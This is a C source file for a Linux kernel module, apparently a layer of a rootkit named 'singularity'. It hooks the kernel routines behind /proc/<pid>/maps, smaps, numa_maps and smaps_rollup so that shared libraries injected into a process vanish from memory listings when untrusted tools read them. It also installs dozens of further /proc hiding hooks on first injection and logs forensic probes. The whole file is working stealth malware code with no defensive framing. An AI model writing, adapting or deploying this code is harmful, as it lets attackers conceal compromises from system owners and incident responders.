// SPDX-License-Identifier: GPL-2.0
/*
 * Layer 6: .so hiding in VMA listings.
 *
 * Primary surfaces:
 *   /proc/<pid>/maps          proc_pid_maps_op->show
 *   /proc/<pid>/smaps         proc_pid_smaps_op->show
 *   /proc/<pid>/numa_maps     proc_pid_numa_maps_op->show
 *   /proc/<pid>/smaps_rollup  single_open(show_smaps_rollup)
 *
 * The seq_operations hooks run once per VMA.  show_smap() emits a whole block
 * (header line plus indented counters), so resetting m->count to the pre-show
 * value removes the block atomically.  No global line buffer is used: parsing
 * happens directly on the seq_file buffer, which makes concurrent readers
 * safe.
 */

#include <linux/kernel.h>
#include <linux/fs.h>
#include <linux/seq_file.h>
#include <linux/sched.h>
#include <linux/ctype.h>
#include <linux/string.h>
#include <linux/dcache.h>
#include "singularity_core.h"

struct sg_vma_line {
	unsigned long start;
	unsigned long end;
	unsigned long offset;
	unsigned long inode;
	char perms[5];
	const char *path;
	size_t path_len;
	bool has_path;
};

static bool sg_parse_hex(const char **pp, const char *end, unsigned long *out)
{
	const char *p = *pp;
	unsigned long val = 0;
	bool any = false;

	while (p < end && isxdigit(*p)) {
		val = (val << 4) | (isdigit(*p) ? (*p - '0')
					       : (tolower(*p) - 'a' + 10));
		p++;
		any = true;
	}
	if (!any)
		return false;
	*pp = p;
	*out = val;
	return true;
}

static bool sg_parse_range(const char *line, size_t len,
			   unsigned long *start, unsigned long *end)
{
	const char *p = line, *limit = line + len;

	if (!sg_parse_hex(&p, limit, start))
		return false;
	if (p >= limit || *p != '-')
		return false;
	p++;
	if (!sg_parse_hex(&p, limit, end))
		return false;
	return *end > *start;
}

static bool sg_parse_maps_line(const char *line, size_t len,
			       struct sg_vma_line *out)
{
	const char *p = line, *limit = line + len;
	unsigned long dev_major = 0, dev_minor = 0;
	int i;

	memset(out, 0, sizeof(*out));

	if (!sg_parse_hex(&p, limit, &out->start))
		return false;
	if (p >= limit || *p != '-')
		return false;
	p++;
	if (!sg_parse_hex(&p, limit, &out->end))
		return false;
	if (out->end <= out->start)
		return false;

	while (p < limit && *p == ' ')
		p++;
	for (i = 0; i < 4 && p < limit; i++, p++)
		out->perms[i] = *p;
	out->perms[4] = '\0';
	if (i < 4)
		return false;

	while (p < limit && *p == ' ')
		p++;
	if (!sg_parse_hex(&p, limit, &out->offset))
		return false;

	/* Device is "major:minor"; skip it. */
	while (p < limit && *p == ' ')
		p++;
	sg_parse_hex(&p, limit, &dev_major);
	if (p < limit && *p == ':') {
		p++;
		sg_parse_hex(&p, limit, &dev_minor);
	}

	while (p < limit && *p == ' ')
		p++;
	{
		unsigned long ino = 0;
		bool any = false;

		while (p < limit && isdigit(*p)) {
			ino = ino * 10 + (*p - '0');
			p++;
			any = true;
		}
		out->inode = any ? ino : 0;
	}

	while (p < limit && *p == ' ')
		p++;
	if (p < limit) {
		out->path = p;
		out->path_len = limit - p;
		while (out->path_len && (out->path[out->path_len - 1] == '\n' ||
					 out->path[out->path_len - 1] == ' '))
			out->path_len--;
		out->has_path = out->path_len > 0;
	}
	return true;
}

static bool sg_line_contains(const char *haystack, size_t haystack_len,
			     const char *needle)
{
	size_t needle_len;

	if (!haystack || !needle || !needle[0])
		return false;
	needle_len = strlen(needle);
	if (needle_len > haystack_len)
		return false;
	return strnstr(haystack, needle, haystack_len) != NULL;
}

static bool sg_entry_matches_line(struct sg_entry *e,
				  const struct sg_vma_line *v)
{
	const char *base;

	if (v->inode && e->inode && v->inode == e->inode)
		return true;

	if (!v->has_path)
		return false;

	base = sg_basename(e->so_path);
	if (sg_line_contains(v->path, v->path_len, e->so_path))
		return true;
	if (base && base[0] && sg_line_contains(v->path, v->path_len, base))
		return true;

	return false;
}

static bool sg_maps_block_hidden(pid_t tgid, const char *line, size_t len,
				 uint64_t flag, const char *surface)
{
	struct sg_entry *e;
	unsigned long irq_flags;
	bool hidden = false;

	spin_lock_irqsave(&g_entries_lock, irq_flags);
	list_for_each_entry(e, &g_entries, list) {
		struct sg_vma_line v;

		if (e->pid != tgid || !(e->flags & flag))
			continue;
		if (!sg_parse_maps_line(line, len, &v))
			continue;
		if (sg_entry_matches_line(e, &v)) {
			hidden = true;
			break;
		}
	}
	spin_unlock_irqrestore(&g_entries_lock, irq_flags);

	if (hidden)
		sg_forensic_log(current->pid, surface, "hidden_vma", 0);
	return hidden;
}

/* ------------------------------------------------------------------------- */
/* maps / smaps / numa_maps                                                   */
/* ------------------------------------------------------------------------- */

static int (*orig_maps_show)(struct seq_file *m, void *v);
static int (*orig_smaps_show)(struct seq_file *m, void *v);
static int (*orig_numa_maps_show)(struct seq_file *m, void *v);

static pid_t sg_seq_tgid(struct seq_file *m)
{
	if (!m || !m->file)
		return 0;
	return sg_tgid_of_pid(sg_dir_pid_from_file(m->file));
}

static int sg_maps_show_common(struct seq_file *m, void *v,
			       int (*orig)(struct seq_file *, void *),
			       uint64_t flag, const char *surface)
{
	size_t before;
	pid_t tgid;
	int rc;

	if (!orig)
		return 0;

	before = m->count;
	rc = orig(m, v);
	if (rc != 0 || m->count <= before || !m->buf)
		return rc;

	tgid = sg_seq_tgid(m);
	if (tgid <= 0 || !sg_entry_pid_has_flags(tgid, flag))
		return rc;
	if (!sg_untrusted_caller() || current->tgid == tgid)
		return rc;

	sg_forensic_note(current->tgid);
	if (sg_maps_block_hidden(tgid, m->buf + before, m->count - before,
				 flag, surface))
		m->count = before;
	return rc;
}

static int sg_hooked_maps_show(struct seq_file *m, void *v)
{
	return sg_maps_show_common(m, v, orig_maps_show, HK_FLAG_MAPS,
				   "proc_maps");
}

static int sg_hooked_smaps_show(struct seq_file *m, void *v)
{
	return sg_maps_show_common(m, v, orig_smaps_show, HK_FLAG_SMAPS,
				   "proc_smaps");
}

static int sg_hooked_numa_maps_show(struct seq_file *m, void *v)
{
	return sg_maps_show_common(m, v, orig_numa_maps_show, HK_FLAG_NUMA_MAPS,
				   "proc_numa_maps");
}

/* ------------------------------------------------------------------------- */
/* smaps_rollup                                                               */
/* ------------------------------------------------------------------------- */

static void sg_smaps_rollup_filter(struct seq_file *m)
{
	sg_forensic_log(current->pid, "proc_smaps_rollup", "probed", 0);
}

/* ------------------------------------------------------------------------- */
/* Lifecycle                                                                  */
/* ------------------------------------------------------------------------- */

static void sg_maps_install(void)
{
	if (g_syms.maps_ops)
		sg_install_hook("l6_maps", SG_HOOK_FNPTR,
				&g_syms.maps_ops->show, sg_hooked_maps_show,
				(void **)&orig_maps_show);
	if (g_syms.smaps_ops)
		sg_install_hook("l6_smaps", SG_HOOK_FNPTR,
				&g_syms.smaps_ops->show, sg_hooked_smaps_show,
				(void **)&orig_smaps_show);
	if (g_syms.numa_maps_ops)
		sg_install_hook("l6_numa_maps", SG_HOOK_FNPTR,
				&g_syms.numa_maps_ops->show,
				sg_hooked_numa_maps_show,
				(void **)&orig_numa_maps_show);

	sg_proc_single_register_flags(SG_SINGLE_SMAPS_ROLLUP,
				      HK_FLAG_SMAPS_ROLLUP,
				      "smaps_rollup",
				      sg_smaps_rollup_filter);
}

static void sg_maps_uninstall(void)
{
	sg_proc_single_unregister(SG_SINGLE_SMAPS_ROLLUP,
				  sg_smaps_rollup_filter);
	sg_uninstall_hook("l6_numa_maps");
	sg_uninstall_hook("l6_smaps");
	sg_uninstall_hook("l6_maps");
}

/* ---- Layer 6 lifecycle aggregation ------------------------------------ */

#define SG_L6_DECL(name) \
	int name##_install(void); void name##_uninstall(void)

SG_L6_DECL(l6_statm);
SG_L6_DECL(l6_limits);
SG_L6_DECL(l6_personality);
SG_L6_DECL(l6_sched);
SG_L6_DECL(l6_cpuset);
SG_L6_DECL(l6_timerslack);
SG_L6_DECL(l6_cgroup);
SG_L6_DECL(l6_oom);
SG_L6_DECL(l6_oom_adj);
SG_L6_DECL(l6_loginuid);
SG_L6_DECL(l6_sessionid);
SG_L6_DECL(l6_coredump_filter);
SG_L6_DECL(l6_comm);
SG_L6_DECL(l6_stat);
SG_L6_DECL(l6_wchan);
SG_L6_DECL(l6_io);
SG_L6_DECL(l6_mounts);
SG_L6_DECL(l6_mountinfo);
SG_L6_DECL(l6_cwd);
SG_L6_DECL(l6_root);
SG_L6_DECL(l6_environ);
SG_L6_DECL(l6_cmdline);
SG_L6_DECL(l6_auxv);
SG_L6_DECL(l6_pagemap);
SG_L6_DECL(l6_mem);
SG_L6_DECL(l6_mincore);
SG_L6_DECL(l6_getdents);
SG_L6_DECL(l6_fd);
SG_L6_DECL(l6_fdinfo);
SG_L6_DECL(l6_task);
SG_L6_DECL(l6_syscall);
SG_L6_DECL(l6_ns);
SG_L6_DECL(l6_kpageflags);
SG_L6_DECL(l6_kpagecount);
SG_L6_DECL(l6_attr);
SG_L6_DECL(l6_vmreadv);

typedef void (*sg_l6_op_fn)(void);

static void sg_l6_install_all(void)
{
	sg_maps_install();

	l6_statm_install(); l6_limits_install(); l6_personality_install();
	l6_sched_install(); l6_cpuset_install(); l6_timerslack_install();
	l6_cgroup_install(); l6_oom_install(); l6_oom_adj_install();
	l6_loginuid_install(); l6_sessionid_install();
	l6_coredump_filter_install(); l6_comm_install(); l6_stat_install();
	l6_wchan_install(); l6_io_install(); l6_mounts_install();
	l6_mountinfo_install(); l6_cwd_install(); l6_root_install();
	l6_environ_install(); l6_cmdline_install(); l6_auxv_install();
	l6_pagemap_install(); l6_mem_install(); l6_mincore_install();
	l6_getdents_install(); l6_fd_install(); l6_fdinfo_install();
	l6_task_install(); l6_syscall_install(); l6_net_init();
	l6_ns_install(); l6_kpageflags_install();
	l6_kpagecount_install(); l6_attr_install(); l6_vmreadv_install();
}

static void sg_l6_uninstall_all(void)
{
	l6_vmreadv_uninstall(); l6_attr_uninstall();
	l6_kpagecount_uninstall(); l6_kpageflags_uninstall();
	l6_ns_uninstall(); l6_net_exit(); l6_syscall_uninstall();
	l6_task_uninstall(); l6_fdinfo_uninstall();
	l6_fd_uninstall(); l6_getdents_uninstall(); l6_mincore_uninstall();
	l6_mem_uninstall(); l6_pagemap_uninstall(); l6_auxv_uninstall();
	l6_cmdline_uninstall(); l6_environ_uninstall(); l6_root_uninstall();
	l6_cwd_uninstall(); l6_mountinfo_uninstall(); l6_mounts_uninstall();
	l6_io_uninstall(); l6_wchan_uninstall(); l6_stat_uninstall();
	l6_comm_uninstall(); l6_coredump_filter_uninstall();
	l6_sessionid_uninstall(); l6_loginuid_uninstall();
	l6_oom_adj_uninstall(); l6_oom_uninstall(); l6_cgroup_uninstall();
	l6_timerslack_uninstall(); l6_cpuset_uninstall(); l6_sched_uninstall();
	l6_personality_uninstall(); l6_limits_uninstall();
	l6_statm_uninstall();

	sg_maps_uninstall();
}

int l6_so_init(void)
{
	return 0;
}

void l6_so_exit(void)
{
	sg_l6_uninstall_all();
}

/* Lazy: install on first injection, uninstall when the last entry leaves. */
void l6_so_on_inject(struct sg_entry *e)
{
	if (sg_entry_count() == 1)
		sg_l6_install_all();
}

void l6_so_on_exit(struct sg_entry *e)
{
	/* == 1 meant removing one of two entries tore layer 6 down entirely. */
	if (sg_entry_count() == 0)
		sg_l6_uninstall_all();
}
